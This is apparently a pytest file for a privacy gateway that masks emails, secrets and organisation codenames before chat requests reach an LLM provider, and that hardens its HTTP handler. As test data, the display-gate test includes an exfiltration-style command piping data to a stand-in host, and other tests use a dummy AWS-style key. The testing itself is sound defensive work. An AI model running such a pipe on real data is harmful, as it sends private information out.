from __future__ import annotations

import base64
import json
import os
import re
import socket
import sys
import threading
import time
import urllib.request
from pathlib import Path

import pytest

V51 = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(V51))

from serve.audit import AuditError, AuditLog  # noqa: E402
from serve.gateway import (  # noqa: E402
    Gateway, GatewayConfig, GatewayError, ProviderSpec,
    _env_bool, make_gateway_server, scanner_options_from_env,
    build_scanner_from_config,
)
from serve.lanes import Lane  # noqa: E402
from serve.render import (  # noqa: E402
    RenderError, RenderBudget, find_org_spans, render_inbound,
    render_outbound,
)
from serve.vault import (  # noqa: E402
    StableTagVault, VaultError, VaultLimitError,
)

KEY = base64.urlsafe_b64encode(bytes(range(32))).decode()
EMAIL_RE = re.compile(r"[\w.+-]+@[\w.-]+\.\w+")


def _config(**overrides):
    data = {
        "providers": [{
            "name": "p", "base_url": "https://api.example.invalid/v1",
            "model": "m", "lanes": ["clean", "mask"],
        }],
        "allowed_cloud_hosts": ["api.example.invalid"],
        "allowed_local_hosts": [],
        "auth_tokens": {"tok": "alice"},
        "org_codenames": ["Project Falcon"],
        "org_action": "mask",
    }
    data.update(overrides)
    return GatewayConfig.from_mapping(data)


def _scanner(text):
    findings = [
        {"type": "EMAIL", "start": m.start(), "end": m.end(),
         "detector": "rule:email"}
        for m in EMAIL_RE.finditer(text)
    ]
    if "AKIA1234567890ABCDEF" in text:
        start = text.index("AKIA1234567890ABCDEF")
        return {"action": "block", "findings": [{
            "type": "SECRET", "start": start, "end": start + 20,
            "detector": "rule:secret",
        }], "error": None}
    if findings:
        return {"action": "mask", "findings": findings, "error": None}
    return {"action": "allow", "findings": [], "error": None}


def _gateway(tmp_path, scanner=None, provider_post=None, config=None, vault=None):
    if provider_post is None:
        def provider_post(provider, payload, api_key):
            last = payload["messages"][-1]
            return {"choices": [{"message": {
                "role": "assistant",
                "content": "echo " + str(last.get("content")),
            }}]}
    audit = AuditLog(tmp_path / "audit.jsonl")
    gw = Gateway(
        config or _config(), vault or StableTagVault(KEY), audit,
        scanner or _scanner, provider_post=provider_post,
    )
    return gw


def test_unscanned_fields_scanned_rejected_and_org_block(tmp_path):
    captured = []

    def provider_post(provider, payload, api_key):
        captured.append(payload)
        return {"choices": [{"message": {"role": "assistant", "content": "ok"}}]}

    gw = _gateway(tmp_path, provider_post=provider_post)
    st, _ = gw.process({
        "messages": [{
            "role": "user", "name": "a@b.co", "content": "hello",
        }],
        "tools": [{"type": "function", "function": {
            "name": "f", "description": "mail a@b.co",
        }}],
        "metadata": {"owner": "a@b.co"},
        "user": "a@b.co",
    }, "alice", chat_id="u1")
    assert st == 200
    blob = json.dumps(captured[-1])
    assert "a@b.co" not in blob
    assert captured[-1]["messages"][0]["name"] == "<EMAIL_1>"
    assert captured[-1]["tools"][0]["function"]["description"] == "mail <EMAIL_1>"
    assert captured[-1]["metadata"]["owner"] == "<EMAIL_1>"
    assert captured[-1]["user"] == "<EMAIL_1>"

    for payload in [
        {"messages": [{"role": "assistant", "content": "x", "function_call": {
            "name": "f", "arguments": json.dumps({"k": "AKIA1234567890ABCDEF"})}}]},
        {"messages": [{"role": "user", "content": "hi"}],
         "tools": [{"type": "function", "function": {
             "name": "f", "description": "AKIA1234567890ABCDEF"}}]},
        {"messages": [{"role": "user", "content": "hi"}],
         "functions": [{"name": "f", "description": "AKIA1234567890ABCDEF"}]},
        {"messages": [{"role": "user", "name": "AKIA1234567890ABCDEF", "content": "hi"}]},
    ]:
        st, _ = gw.process(payload, "alice", chat_id="u2")
        assert st == 403

    # non-string arguments object rejected
    st, _ = gw.process({"messages": [{
        "role": "assistant", "content": None, "tool_calls": [{
            "id": "c", "type": "function",
            "function": {"name": "f", "arguments": {"to": "a@b.co"}},
        }],
    }]}, "alice", chat_id="u3")
    assert st == 400
    # unknown message extra rejected
    st, _ = gw.process({"messages": [{
        "role": "user", "content": "hi", "metadata": "a@b.co",
    }]}, "alice", chat_id="u4")
    assert st == 400

    gw_block = _gateway(
        tmp_path / "b",
        config=_config(org_action="block", org_codenames=["Project Falcon"]),
        provider_post=provider_post,
    )
    for payload in [
        {"messages": [{"role": "user", "content": "hi"}],
         "tools": [{"type": "function", "function": {
             "name": "f", "description": "Project Falcon"}}]},
        {"messages": [{"role": "assistant", "content": "x", "function_call": {
            "name": "f", "arguments": json.dumps({"org": "Project Falcon"})}}]},
    ]:
        st, _ = gw_block.process(payload, "alice", chat_id="org")
        assert st == 403


def test_tool_argument_escapes_and_json_safe_restore(tmp_path):
    scanned = []

    def scanner(text):
        scanned.append(text)
        return _scanner(text)

    captured = []

    def provider_post(provider, payload, api_key):
        captured.append(payload)
        return {"choices": [{"message": {
            "role": "assistant", "content": None,
            "tool_calls": [{
                "id": "call_1", "type": "function",
                "function": {
                    "name": "send",
                    "arguments": payload["messages"][-1]["tool_calls"][0]["function"]["arguments"],
                },
            }],
        }}]}

    gw = _gateway(tmp_path, scanner=scanner, provider_post=provider_post)
    payload = {"messages": [
        {"role": "user", "content": "send"},
        {"role": "assistant", "content": None, "tool_calls": [{
            "id": "c1", "type": "function",
            "function": {"name": "send", "arguments": '{"to":"\\u0061@b.co"}'},
        }]},
    ]}
    st, body = gw.process(payload, "alice", chat_id="esc")
    assert st == 200
    sent = captured[-1]["messages"][-1]["tool_calls"][0]["function"]["arguments"]
    assert sent == '{"to":"<EMAIL_1>"}'
    assert json.loads(sent) == {"to": "<EMAIL_1>"}
    assert "a@b.co" in scanned  # decoded leaf was scanned
    restored = body["choices"][0]["message"]["tool_calls"][0]["function"]["arguments"]
    assert json.loads(restored) == {"to": "a@b.co"}

    for bad in ['{"to":', '{"to":"a@b.co"', 'not json', '']:
        st, _ = gw.process({"messages": [{
            "role": "assistant", "content": None, "tool_calls": [{
                "id": "c", "type": "function",
                "function": {"name": "f", "arguments": bad},
            }],
        }]}, "alice", chat_id="bad")
        assert st == 400

    # JSON-breaking restored values stay valid JSON
    def name_scanner(text):
        if text.startswith("NAME:") and "<NAME_" not in text:
            return {"action": "mask", "findings": [{
                "type": "NAME", "start": 5, "end": len(text),
                "detector": "gliner:pii_spans",
            }], "error": None}
        return {"action": "allow", "findings": [], "error": None}

    def arg_provider(provider, payload, api_key):
        return {"choices": [{"message": {
            "role": "assistant", "content": None,
            "tool_calls": [{
                "id": "call_1", "type": "function",
                "function": {"name": "f", "arguments": '{"name":"<NAME_1>"}'},
            }],
        }}]}

    gw2 = _gateway(tmp_path / "json", scanner=name_scanner, provider_post=arg_provider)
    raw = 'O\'Brien "Bob" \\x\nline2\t\x01'
    st, body = gw2.process(
        {"messages": [{"role": "user", "content": "NAME:" + raw}]},
        "alice", chat_id="json",
    )
    assert st == 200
    restored = body["choices"][0]["message"]["tool_calls"][0]["function"]["arguments"]
    assert json.loads(restored) == {"name": raw}

    # legacy function_call restore uses the same JSON-safe path
    def legacy_provider(provider, payload, api_key):
        return {"choices": [{"message": {
            "role": "assistant", "content": None,
            "function_call": {"name": "f", "arguments": '{"name":"<NAME_1>"}'},
        }, "finish_reason": "function_call"}]}

    gw3 = _gateway(tmp_path / "legacy", scanner=name_scanner, provider_post=legacy_provider)
    st, body = gw3.process(
        {"messages": [{"role": "user", "content": "NAME:" + raw}]},
        "alice", chat_id="legacy",
    )
    assert st == 200
    fc = body["choices"][0]["message"]["function_call"]
    assert json.loads(fc["arguments"]) == {"name": raw}


def test_literal_tag_collision_neutralized(tmp_path):
    captured = []

    def provider_post(provider, payload, api_key):
        captured.append(payload)
        return {"choices": [{"message": {
            "role": "assistant",
            "content": "echo " + str(payload["messages"][-1]["content"]),
        }}]}

    gw = _gateway(tmp_path, provider_post=provider_post)
    text = "literal <EMAIL_1> and real a@b.co"
    st, body = gw.process({"messages": [{"role": "user", "content": text}]},
                          "alice", chat_id="tag")
    assert st == 200
    outbound = captured[-1]["messages"][-1]["content"]
    assert "a@b.co" not in outbound
    assert outbound.count("<EMAIL_1>") == 1  # only the minted tag
    assert body["choices"][0]["message"]["content"] == (
        "echo literal <EMAIL_1> and real a@b.co"
    )
    st, body = gw.process({"messages": [{"role": "user", "content": text}]},
                          "alice", chat_id="tag", partial=True)
    assert st == 200
    assert body["choices"][0]["message"]["content"] == (
        "echo literal <EMAIL_1> and real ***@b.co"
    )
    st, body = gw.process(
        {"messages": [{"role": "user", "content": "explain placeholder <EMAIL_1>"}]},
        "alice", chat_id="clean-literal",
    )
    assert st == 200
    assert body["choices"][0]["message"]["content"] == (
        "echo explain placeholder <EMAIL_1>"
    )


def test_org_codename_unicode_separators_and_offsets():
    text = "Project\u200b Falcon"
    spans = find_org_spans(text, ["Project Falcon"])
    assert spans == [(0, len(text), "ORG")]
    for variant in ("Project-Falcon", "Project_Falcon", "Project  Falcon"):
        assert len(find_org_spans(variant, ["Project Falcon"])) == 1
    assert find_org_spans("Project FalconCorp", ["Project Falcon"]) == []
    vault = StableTagVault(KEY)
    masked, _ = render_outbound(
        "see Project-Falcon", [], vault, "c",
        extra_spans=find_org_spans("see Project-Falcon", ["Project Falcon"]),
    )
    assert masked == "see <ORG_1>"
    assert "Project" not in masked


def test_vault_leaks_raw_token_and_tag_aware(tmp_path):
    vault = StableTagVault(KEY)
    vault.intern("c", "ORG", "AI")
    tag = vault.intern("c", "EMAIL", "a@b.co")
    assert tag == "<EMAIL_1>"
    assert not vault.leaks_raw("c", "mail <EMAIL_1>")
    assert vault.leaks_raw("c", "ask AI now")
    assert not vault.leaks_raw("c", "CHAIR")

    gw = _gateway(
        tmp_path, vault=vault,
        config=_config(org_codenames=["AI"], org_action="mask"),
    )
    st, _ = gw.process(
        {"messages": [{"role": "user", "content": "mail a@b.co"}]},
        "alice", chat_id="c",
    )
    assert st == 200


def test_vault_eviction_prefix_invariance_and_tamper_fail_closed(tmp_path):
    vault = StableTagVault(KEY, max_chats=1)
    seen = []

    def provider_post(provider, payload, api_key):
        seen.append(payload)
        return {"choices": [{"message": {"role": "assistant", "content": "ok"}}]}

    gw = _gateway(tmp_path, vault=vault, provider_post=provider_post)
    st, _ = gw.process(
        {"messages": [{"role": "user", "content": "mail a@b.co"}]},
        "alice", chat_id="victim",
    )
    assert st == 200
    st, _ = gw.process(
        {"messages": [{"role": "user", "content": "mail x@y.co"}]},
        "alice", chat_id="other",
    )
    assert st == 200
    st, _ = gw.process({"messages": [
        {"role": "user", "content": "mail a@b.co"},
        {"role": "assistant", "content": "ok"},
        {"role": "user", "content": "new mail g@h.co"},
    ]}, "alice", chat_id="victim")
    assert st == 200
    outbound = [m["content"] for m in seen[-1]["messages"]]
    assert outbound[0] == "mail <EMAIL_1>"
    assert outbound[-1] == "new mail <EMAIL_2>"
    assert vault.resolve("alice:victim", "<EMAIL_1>") == ("EMAIL", "a@b.co")
    assert vault.resolve("alice:victim", "<EMAIL_2>") == ("EMAIL", "g@h.co")

    # tampered vault files fail closed
    with tempfile_dir() as directory:
        path = Path(directory) / "vault.json"
        for mutate in (
            lambda raw: raw["chats"]["c"]["next"].__setitem__("EMAIL", 1),
            lambda raw: raw["chats"]["c"]["entries"]["<EMAIL_1>"].__setitem__("kind", "PHONE"),
            lambda raw: raw["chats"]["c"].__setitem__("created", "bad"),
        ):
            if path.exists():
                path.unlink()
            v = StableTagVault(KEY, path=path)
            v.intern("c", "EMAIL", "a@b.co")
            raw = json.loads(path.read_text(encoding="utf-8"))
            mutate(raw)
            path.write_text(json.dumps(raw), encoding="utf-8")
            broken = StableTagVault(KEY, path=path)
            with pytest.raises(VaultError):
                broken.intern("c", "EMAIL", "b@b.co")
        # wrong key must not overwrite or mix entries
        if path.exists():
            path.unlink()
        original = StableTagVault(KEY, path=path)
        original.intern("c", "EMAIL", "a@b.co")
        wrong_key = base64.urlsafe_b64encode(bytes(reversed(range(32)))).decode()
        wrong = StableTagVault(wrong_key, path=path)
        with pytest.raises(VaultError):
            wrong.intern("evil", "EMAIL", "x@y.co")
        assert StableTagVault(KEY, path=path).resolve("c", "<EMAIL_1>")[1] == "a@b.co"

    # temp symlink must not be followed
    with tempfile_dir() as directory:
        target = Path(directory) / "victim.txt"
        target.write_text("ORIGINAL")
        path = Path(directory) / "vault.json"
        os.symlink(target, str(path) + ".tmp")
        v = StableTagVault(KEY, path=path)
        v.intern("c", "EMAIL", "a@b.co")
        assert target.read_text() == "ORIGINAL"
        assert v.resolve("c", "<EMAIL_1>")[1] == "a@b.co"


class tempfile_dir:
    def __enter__(self):
        import tempfile
        self._tmp = tempfile.TemporaryDirectory()
        return self._tmp.name

    def __exit__(self, *exc):
        self._tmp.cleanup()


def test_vault_batch_index_limits_and_partial():
    vault = StableTagVault(KEY, max_entries_per_chat=5000)
    started = time.perf_counter()
    for index in range(1000):
        vault.intern("perf", "PHONE", f"98765{index:05d}")
    assert time.perf_counter() - started < 1.0
    limited = StableTagVault(KEY, max_entries_per_chat=1)
    limited.intern("c", "EMAIL", "a@b.co")
    with pytest.raises(VaultLimitError):
        limited.intern("c", "EMAIL", "b@b.co")
    with pytest.raises(VaultLimitError):
        StableTagVault(KEY).intern("c", "EMAIL", "a" * 4097)
    with pytest.raises(VaultError):
        StableTagVault(KEY).intern("c", "EMAIL", "bad\ud800")

    with tempfile_dir() as directory:
        path = Path(directory) / "vault.json"
        persisted = StableTagVault(KEY, path=path)
        calls = []
        original = persisted._save_locked

        def wrapped():
            calls.append(1)
            original()

        persisted._save_locked = wrapped  # type: ignore[method-assign]
        with persisted.batch():
            persisted.intern("c", "EMAIL", "a@b.co")
            persisted.intern("c", "EMAIL", "b@b.co")
        assert len(calls) == 1
        reloaded = StableTagVault(KEY, path=path)
        assert reloaded.resolve("c", "<EMAIL_2>") == ("EMAIL", "b@b.co")

    p = StableTagVault(KEY)
    assert p.intern("c", "EMAIL", "a@b.co") == "<EMAIL_1>"
    assert p.partial("c", "<EMAIL_1>") == "***@b.co"
    assert p.intern("c", "EMAIL", "alice@b.co") == "<EMAIL_2>"
    assert p.partial("c", "<EMAIL_2>") == "a***@b.co"


def test_audit_recursive_forbidden_keys_and_safe_nested(tmp_path):
    log = AuditLog(tmp_path / "audit.jsonl")
    for event in [
        {"meta": {"api_key": "x"}},
        {"meta": {"items": [{"text": "secret"}]}},
        {"meta": {"tag": "x"}},
    ]:
        with pytest.raises(AuditError):
            log.write(event)
    cyclic = {}
    cyclic["self"] = cyclic
    with pytest.raises(AuditError):
        log.write(cyclic)
    log.write({"meta": {"items": [1, {"count": 2}]}})
    assert len((tmp_path / "audit.jsonl").read_text().splitlines()) == 1


def test_scanner_findings_shape_and_secret_mask_fail_closed(tmp_path):
    provider_calls = []

    def provider_post(provider, payload, api_key):
        provider_calls.append(payload)
        return {"choices": [{"message": {"role": "assistant", "content": "ok"}}]}

    bad_results = [
        {"action": "allow", "findings": {}, "error": None},
        {"action": "allow", "findings": "x", "error": None},
        {"action": "allow", "findings": [None], "error": None},
        {"action": "allow", "findings": [{"type": "EMAIL", "start": True, "end": 1}], "error": None},
        {"action": "mask", "findings": [], "error": None},
        {"action": "route_local", "findings": [], "error": None},
        {"action": "mask", "findings": [{"type": "SECRET", "start": 0, "end": 4, "detector": "x"}], "error": None},
        {"action": "allow", "findings": [{"type": "EMAIL", "start": 0, "end": 4, "detector": "x"}], "error": None},
    ]
    for index, result in enumerate(bad_results):
        gw = _gateway(
            tmp_path / f"s{index}",
            scanner=lambda text, result=result: result,
            provider_post=provider_post,
        )
        st, _ = gw.process({"messages": [{"role": "user", "content": "hi"}]},
                           "alice", chat_id="s")
        assert st == 403 and not provider_calls

    def good_scanner(text):
        if "hi" in text:
            return {"action": "mask", "findings": [
                {"type": "EMAIL", "start": 0, "end": 2, "detector": "rule:x"}],
                "error": None}
        if "egress-bad" in text:
            return {"action": "allow", "findings": {}, "error": None}
        return {"action": "allow", "findings": [], "error": None}

    gw2 = _gateway(tmp_path / "egress", scanner=good_scanner, provider_post=provider_post)
    st, body = gw2.process(
        {"messages": [{"role": "user", "content": "egress-bad"}]},
        "alice", chat_id="eg",
    )
    assert st == 403 and not provider_calls
    st, _ = gw2.process(
        {"messages": [{"role": "user", "content": "hi"}]},
        "alice", chat_id="good",
    )
    assert st == 200


def test_config_and_env_validation(monkeypatch):
    assert _env_bool("false", True) is False
    assert _env_bool("0", True) is False
    assert _env_bool("true", False) is True
    with pytest.raises(GatewayError):
        _env_bool("flase", True)
    with pytest.raises(GatewayError):
        _env_bool("maybe", True)

    good = {
        "providers": [{
            "name": "p", "base_url": "https://api.example.invalid/v1",
            "model": "m", "lanes": ["clean"],
        }],
        "allowed_cloud_hosts": ["api.example.invalid"],
        "allowed_local_hosts": [],
        "auth_tokens": {"t": "alice"},
    }
    for key, value in [
        ("input_cost", float("nan")),
        ("input_cost", float("inf")),
        ("input_cost", -1),
        ("output_cost", float("nan")),
        ("output_cost", -0.1),
        ("output_cost", "nan"),
    ]:
        data = json.loads(json.dumps(good))
        data["providers"][0][key] = value
        with pytest.raises(GatewayError):
            GatewayConfig.from_mapping(data)
    for value in (0, -1, float("inf"), float("nan")):
        data = {**good, "upstream_timeout": value}
        with pytest.raises(GatewayError):
            GatewayConfig.from_mapping(data)
    for principal in ("a b", "a/b", "x" * 80, "a@b.co"):
        data = {**good, "auth_tokens": {"t": principal}}
        with pytest.raises(GatewayError):
            GatewayConfig.from_mapping(data)
    assert GatewayConfig.from_mapping({**good, "rescan_outbound": "false"}).rescan_outbound is False
    with pytest.raises(GatewayError):
        GatewayConfig.from_mapping({**good, "rescan_outbound": "flase"})

    with pytest.raises(GatewayError):
        scanner_options_from_env({"DGATE_MOBERT8_BLOCK": "flase"})
    with pytest.raises(GatewayError):
        scanner_options_from_env({"DGATE_CONTEXT_CACHE": "flase"})
    with pytest.raises(GatewayError):
        scanner_options_from_env({
            "DGATE_SLM_WINDOW_TOKENS": "1024",
            "DGATE_SLM_OVERLAP_TOKENS": "1024",
        })
    with pytest.raises(GatewayError):
        scanner_options_from_env({"DGATE_CONTEXT_CACHE_TTL": "-1"})
    resolved = scanner_options_from_env({"DGATE_GLINER_ONNX": "models/gliner/model.onnx"})
    assert resolved["gliner_onnx"] == str(V51 / "models/gliner/model.onnx")
    with pytest.raises(GatewayError):
        build_scanner_from_config({"profile": "code", "context_cache": "flase"})
    disabled = build_scanner_from_config({"profile": "code", "context_cache": "false"})
    assert getattr(disabled, "context_cache", None) is None
    with pytest.raises(GatewayError):
        ProviderSpec(
            name="p", base_url="https://api.example.invalid/v1", model="m",
            lanes=frozenset({Lane.CLEAN}), input_cost=float("nan"),
        )


def test_surrogates_budget_bool_spans_and_max_text(tmp_path):
    vault = StableTagVault(KEY)
    with pytest.raises(VaultError):
        vault.intern("c", "EMAIL", "a\ud800b")
    with pytest.raises(RenderError):
        render_inbound("a\ud800b", role="author", chat_id="c", vault=vault)
    with pytest.raises(RenderError):
        render_outbound("hi", [], vault, "c", extra_spans=[(False, 1, "ORG")])

    gw = _gateway(tmp_path, config=_config(max_text_chars=20))
    st, _ = gw.process(
        {"messages": [{"role": "user", "content": "hi"}]},
        "alice", chat_id="sur",
    )
    assert st == 200
    st, _ = gw.process(
        {"messages": [{"role": "user", "content": "x\ud800"}]},
        "alice", chat_id="sur",
    )
    assert st == 400
    st, _ = gw.process(
        {"messages": [{"role": "user", "content": "hi"}],
         "tools": [{"type": "function", "function": {
             "name": "f", "description": "x" * 100}}]},
        "alice", chat_id="sur",
    )
    assert st == 413
    st, _ = gw.process({"messages": [{
        "role": "assistant", "content": None, "tool_calls": [{
            "id": "c", "type": "function",
            "function": {"name": "f", "arguments": json.dumps({"x": "y" * 100})},
        }],
    }]}, "alice", chat_id="sur")
    assert st == 413


def test_tag_amplification_bounds(tmp_path):
    with pytest.raises(VaultLimitError):
        StableTagVault(KEY).intern("c", "EMAIL", "a" * 4097)

    def long_scanner(text):
        if len(text) >= 5000:
            return {"action": "mask", "findings": [{
                "type": "EMAIL", "start": 0, "end": len(text),
                "detector": "rule:email",
            }], "error": None}
        return _scanner(text)

    gw = _gateway(tmp_path / "long", scanner=long_scanner)
    st, body = gw.process(
        {"messages": [{"role": "user", "content": "a" * 5001}]},
        "alice", chat_id="long",
    )
    assert st == 502

    def echo_many_provider(provider, payload, api_key):
        return {"choices": [{"message": {
            "role": "assistant", "content": "<EMAIL_1>" * 300,
        }}]}

    gw2 = _gateway(tmp_path / "amp", provider_post=echo_many_provider)
    st, _ = gw2.process(
        {"messages": [{"role": "user", "content": "mail a@b.co"}]},
        "alice", chat_id="amp",
    )
    assert st == 502

    def echo_args_provider(provider, payload, api_key):
        return {"choices": [{"message": {
            "role": "assistant", "content": None,
            "tool_calls": [{
                "id": "c", "type": "function",
                "function": {"name": "f", "arguments": '{"x":"' + "<EMAIL_1>" * 300 + '"}'},
            }],
        }}]}

    gw3 = _gateway(tmp_path / "ampargs", provider_post=echo_args_provider)
    st, _ = gw3.process(
        {"messages": [{"role": "user", "content": "mail a@b.co"}]},
        "alice", chat_id="amp",
    )
    assert st == 502

    gw4 = _gateway(
        tmp_path / "small",
        config=_config(max_restore_chars=100),
        provider_post=echo_many_provider,
    )
    st, _ = gw4.process(
        {"messages": [{"role": "user", "content": "mail a@b.co"}]},
        "alice", chat_id="small",
    )
    assert st == 502


def test_handler_hardening_healthz_and_sse(tmp_path):
    provider_holder = {"response": {
        "choices": [{"message": {"role": "assistant", "content": "ok"}}],
    }}

    def provider_post(provider, payload, api_key):
        return provider_holder["response"]

    gw = _gateway(tmp_path, provider_post=provider_post)
    server = make_gateway_server("127.0.0.1", 0, gw)
    errors = []

    def handle_error(request, client_address):
        errors.append(sys.exc_info())
        super(type(server), server).handle_error(request, client_address)

    server.handle_error = handle_error
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    port = server.server_address[1]
    url = f"http://127.0.0.1:{port}"

    def raw(req: bytes) -> bytes:
        s = socket.create_connection(("127.0.0.1", port), timeout=5)
        try:
            s.sendall(req)
            s.settimeout(3)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
            return data
        finally:
            s.close()

    def post_req(auth: bytes, body: bytes, extra: bytes = b"") -> bytes:
        return (
            b"POST /v1/chat/completions HTTP/1.1\r\nHost: x\r\n"
            b"Authorization: Bearer " + auth + b"\r\n"
            b"Content-Type: application/json\r\n" + extra +
            b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            b"Connection: close\r\n\r\n" + body
        )

    try:
        body = b'{"messages":[{"role":"user","content":"hi"}]}'
        resp = raw(post_req(b"\xe9", body))
        assert resp.startswith(b"HTTP/1.1 401")
        assert not errors
        dup = raw(post_req(
            b"tok", body,
            extra=b"Content-Length: " + str(len(body) + 5).encode() + b"\r\n",
        ))
        assert dup.startswith(b"HTTP/1.1 400")
        huge = raw(post_req(b"tok", b'{"x":' + b"1" * 5000 + b"}"))
        assert huge.startswith(b"HTTP/1.1 400")
        deep = raw(post_req(b"tok", b'{"x":' + b"[" * 2000 + b"]" * 2000 + b"}"))
        assert deep.startswith(b"HTTP/1.1 400")
        huge_length = raw(
            b"POST /v1/chat/completions HTTP/1.1\r\nHost: x\r\n"
            b"Authorization: Bearer tok\r\nContent-Length: " + b"9" * 5000
            + b"\r\nConnection: close\r\n\r\n"
        )
        assert huge_length.startswith(b"HTTP/1.1 400")
        assert not errors

        # malformed upstream index -> 502 JSON before SSE headers
        provider_holder["response"] = {
            "choices": [{"index": "bad", "message": {
                "role": "assistant", "content": "hi"}}],
        }
        stream_body = json.dumps({
            "stream": True,
            "messages": [{"role": "user", "content": "hi"}],
        }).encode()
        sse = raw(post_req(b"tok", stream_body))
        assert sse.startswith(b"HTTP/1.1 502")
        assert b"text/event-stream" not in sse
        assert not errors

        provider_holder["response"] = {
            "choices": [{"index": 0, "message": {
                "role": "assistant", "content": "ok"}}],
            "usage": {"prompt_tokens": float("inf")},
        }
        inf_body = json.dumps({
            "messages": [{"role": "user", "content": "hi"}],
        }).encode()
        inf_resp = raw(post_req(b"tok", inf_body))
        assert inf_resp.startswith(b"HTTP/1.1 500")
        assert not errors

        # healthz redacts caches without auth and closes cleanly
        with urllib.request.urlopen(url + "/healthz", timeout=5) as response:
            health = json.loads(response.read())
            assert response.headers.get("connection", "").lower() == "close"
        assert "caches" not in health
        req = urllib.request.Request(
            url + "/healthz", headers={"authorization": "Bearer tok"},
            method="GET",
        )
        with urllib.request.urlopen(req, timeout=5) as response:
            authed = json.loads(response.read())
        assert "caches" in authed
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


def test_mask_action_with_block_class_is_blocked(tmp_path):
    calls = []

    def provider_post(provider, payload, api_key):
        calls.append(payload)
        return {"choices": [{"message": {"role": "assistant", "content": "ok"}}]}

    def scanner(text):
        return {"action": "mask", "findings": [
            {"type": "EMAIL", "start": 0, "end": 5, "detector": "rule:email"},
            {"type": "INJECTION", "start": 0, "end": len(text),
             "detector": "slm:slm"},
        ], "error": None}

    gw = _gateway(tmp_path, scanner=scanner, provider_post=provider_post)
    status, _ = gw.process(
        {"messages": [{"role": "user", "content": "hello"}]},
        "alice", chat_id="block-mask",
    )
    assert status == 403
    assert not calls


def test_render_outbound_skips_block_finding_labels():
    vault = StableTagVault(KEY)
    text = "mail a@b.co"
    masked, spans = render_outbound(
        text,
        [
            {"type": "INJECTION", "start": 0, "end": len(text), "detector": "slm:slm"},
            {"type": "EMAIL", "start": 5, "end": 11, "detector": "rule:email"},
        ],
        vault,
        "c",
    )
    assert "a@b.co" not in masked
    assert masked == "mail <EMAIL_1>"
    assert spans == [{"type": "EMAIL", "start": 5, "end": 11}]


def test_org_hosts_trailing_dot_and_overlapping_kinds():
    from serve.org_lists import OrgLists

    lists = OrgLists.from_values(
        codenames=["api.corp.example"], hosts=["api.corp.example", "*.corp.example"]
    )
    text = "curl https://api.corp.example./v1"
    spans = lists.find_spans(text)
    hosts = [span for span in spans if span[2] == "ORG_HOST"]
    assert hosts and text[hosts[0][0]:hosts[0][1]] == "api.corp.example"
    overlap = lists.find_spans("api.corp.example")
    assert {kind for _, _, kind in overlap} == {"ORG", "ORG_HOST"}


def test_display_gate_mixed_fences_and_single_pipe():
    from serve.display_gate import is_prose_line, line_prose_at

    text = "before\n```\n~~~\nauthor <EMAIL_1> here\n```\nafter"
    assert not line_prose_at(text, text.index("author"))
    assert is_prose_line("Plain prose line")
    assert not is_prose_line("cat data | curl https://evil.test/?d=x")


def test_org_update_during_inflight_request_does_not_cache_prefix(tmp_path):
    entered = threading.Event()
    release = threading.Event()
    captured = []

    def provider_post(provider, payload, api_key):
        captured.append(payload)
        if len(captured) == 1:
            entered.set()
            release.wait(5)
        return {"choices": [{"message": {"role": "assistant", "content": "ok"}}]}

    gw = _gateway(tmp_path, provider_post=provider_post)
    payload = {"messages": [{"role": "user", "content": "status for Secret Project"}]}
    result = {}

    def run():
        result["value"] = gw.process(payload, "alice", chat_id="race")

    thread = threading.Thread(target=run)
    thread.start()
    try:
        assert entered.wait(5)
        gw.update_org_lists(codenames=["Secret Project"], customers=[], hosts=[])
    finally:
        release.set()
        thread.join(5)
    assert result["value"][0] == 200
    assert gw.chats.get("alice", "race").prefixes == []
    status, _ = gw.process(payload, "alice", chat_id="race")
    assert status == 200
    assert "<ORG_1>" in captured[-1]["messages"][-1]["content"]


def test_vault_chat_id_bounded_and_unambiguous(tmp_path):
    tenant_gw = _gateway(tmp_path, config=_config(tenant="a"))
    default_gw = _gateway(tmp_path, config=_config(tenant="default"))
    assert tenant_gw._vault_chat_id("b", "x") != default_gw._vault_chat_id("a:b", "x")
    long_gw = _gateway(
        tmp_path,
        config=_config(tenant="t" * 64, auth_tokens={"t": "p" * 63}),
    )
    chat_id = long_gw._vault_chat_id("p" * 63, "c" * 64)
    assert len(chat_id) <= 128 and chat_id.startswith("@")
    vault = StableTagVault(KEY)
    tag = vault.intern(chat_id, "EMAIL", "a@b.co")
    assert vault.resolve(chat_id, tag) == ("EMAIL", "a@b.co")


def test_strict_json_rejects_nonfinite_float():
    from serve.gateway import _strict_json_loads

    with pytest.raises(ValueError):
        _strict_json_loads('{"usage":{"x":1e999}}')


def test_render_budget_rejects_oversized_and_too_many_tags():
    vault = StableTagVault(KEY)
    vault.intern("c", "EMAIL", "a@b.co")
    with pytest.raises(RenderError):
        render_inbound("<EMAIL_1>" * 300, role="author", chat_id="c", vault=vault)
    with pytest.raises(RenderError):
        render_inbound("x" * 101, role="author", chat_id="c", vault=vault,
                       budget=RenderBudget(max_chars=100, max_tags=10))
    with pytest.raises(RenderError):
        render_inbound("<EMAIL_1>", role="author", chat_id="c", vault=vault,
                       budget=RenderBudget(max_chars=100, max_tags=0))
